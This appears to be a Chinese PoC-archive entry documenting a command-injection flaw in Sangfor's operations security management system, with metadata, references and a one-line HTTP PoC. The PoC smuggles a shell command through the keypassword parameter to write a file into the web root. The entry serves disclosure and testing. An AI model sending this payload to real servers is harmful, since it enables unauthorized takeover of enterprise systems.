---
title: 深信服运维安全管理系统 protocol/session 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: 深信服
product: 深信服运维安全管理系统
published: '2025-11-14'
poc: Public
language: http
source: https://gobysec.net/updates#Sangfor
biupoc_url: https://poc.biu.life/ti/nn1QDm6ueInInUTL9cugNEFZ9zdeEPZGkDWr1q_BaAiazD2h2Ek_D7VLbtRTwCrVcq5oE6H6Fi4EbH23NXKAgUWGFoxBJx7bYmHBY4BxSKXQ9o8fu4l4MtmgwkYCAYSn
references:
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://nvd.nist.gov/vuln/detail/CVE-2025-15501
- https://github.com/master-abc/cve/issues/14
- https://github.com/master-abc/cve/issues/11
- https://blog.csdn.net/murphysec/article/details/149082475
- https://h4cker.zip/post/fe0ada/
- https://radar.offseq.com/threat/cve-2025-15500-os-command-injection-in-sangfor-ope-5c54cb5a
- https://www.sangfor.com.cn/sec_center/bulletins
- https://vuldb.com/?id.340346
- https://bdziyi.com/61628/
---

# 深信服运维安全管理系统 protocol/session 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nn1QDm6ueInInUTL9cugNEFZ9zdeEPZGkDWr1q_BaAiazD2h2Ek_D7VLbtRTwCrVcq5oE6H6Fi4EbH23NXKAgUWGFoxBJx7bYmHBY4BxSKXQ9o8fu4l4MtmgwkYCAYSn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2025-11-14
- **PoC 状态**：Public

## 描述

深信服运维安全管理系统是一款用于企业网络安全管理的综合性解决方案，提供多种安全功能以保障企业网络的安全性。系统的 protocol/session 接口存在命令执行漏洞，攻击者可以通过该漏洞执行任意系统命令，从而控制服务器或窃取敏感信息。

## PoC

```http
GET /isomp-protocol/protocol/session?keyPath=/etc/passwd&protocol=ssh&keypassword=123456%27%3Becho+fd827c76d2+%3E%20/usr/local/tomcat/webapps/fort/trust/version/randomstr.txt;&sshd=1 HTTP/1.1
```

独立文件：[`pocs/2025/2025_深信服运维安全管理系统-protocol-session-命令执行漏洞.http`](../../pocs/2025/2025_深信服运维安全管理系统-protocol-session-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Sangfor
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://nvd.nist.gov/vuln/detail/CVE-2025-15501
- https://github.com/master-abc/cve/issues/14
- https://github.com/master-abc/cve/issues/11
- https://blog.csdn.net/murphysec/article/details/149082475
- https://h4cker.zip/post/fe0ada/
- https://radar.offseq.com/threat/cve-2025-15500-os-command-injection-in-sangfor-ope-5c54cb5a
- https://www.sangfor.com.cn/sec_center/bulletins
- https://vuldb.com/?id.340346
- https://bdziyi.com/61628/
